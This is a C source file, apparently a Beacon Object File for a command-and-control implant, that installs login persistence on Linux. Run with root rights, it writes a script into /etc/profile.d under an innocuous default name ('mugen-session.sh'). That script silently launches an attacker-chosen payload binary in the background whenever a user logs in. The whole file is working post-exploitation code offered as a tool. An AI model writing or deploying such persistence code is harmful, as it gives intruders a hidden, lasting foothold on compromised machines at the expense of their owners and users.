/*
 * persist-profiled - drop /etc/profile.d script that executes payload at login
 * str: absolute path to payload binary
 * optional str: script basename (default mugen-session.sh)
 */
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include "beacon.h"

void go(char* args, int len)
{
    datap parser;
    BeaconDataParse(&parser, args, len);
    int   slen = 0;
    char* payload = BeaconDataExtract(&parser, &slen);
    char* name    = BeaconDataExtract(&parser, &slen);

    if (!payload || !payload[0]) {
        BeaconPrintf(CALLBACK_ERROR, "Usage: str:/path/payload [str:scriptname.sh]\n");
        return;
    }
    if (access(payload, X_OK) != 0 && access(payload, R_OK) != 0) {
        BeaconPrintf(CALLBACK_ERROR, "payload not found: %s\n", payload);
        return;
    }
    if (geteuid() != 0) {
        BeaconPrintf(CALLBACK_ERROR, "requires root for /etc/profile.d\n");
        return;
    }
    if (!name || !name[0])
        name = "mugen-session.sh";

    char path[256];
    snprintf(path, sizeof(path), "/etc/profile.d/%s", name);
    if (strstr(name, "..") || strchr(name, '/')) {
        BeaconPrintf(CALLBACK_ERROR, "invalid script name\n");
        return;
    }

    FILE* f = fopen(path, "w");
    if (!f) {
        BeaconPrintf(CALLBACK_ERROR, "cannot write %s\n", path);
        return;
    }
    fprintf(f, "#!/bin/sh\n[ -x '%s' ] && '%s' >/dev/null 2>&1 &\n", payload, payload);
    fclose(f);
    chmod(path, 0755);
    BeaconPrintf(CALLBACK_OUTPUT, "[+] profile.d persistence: %s\n", path);
}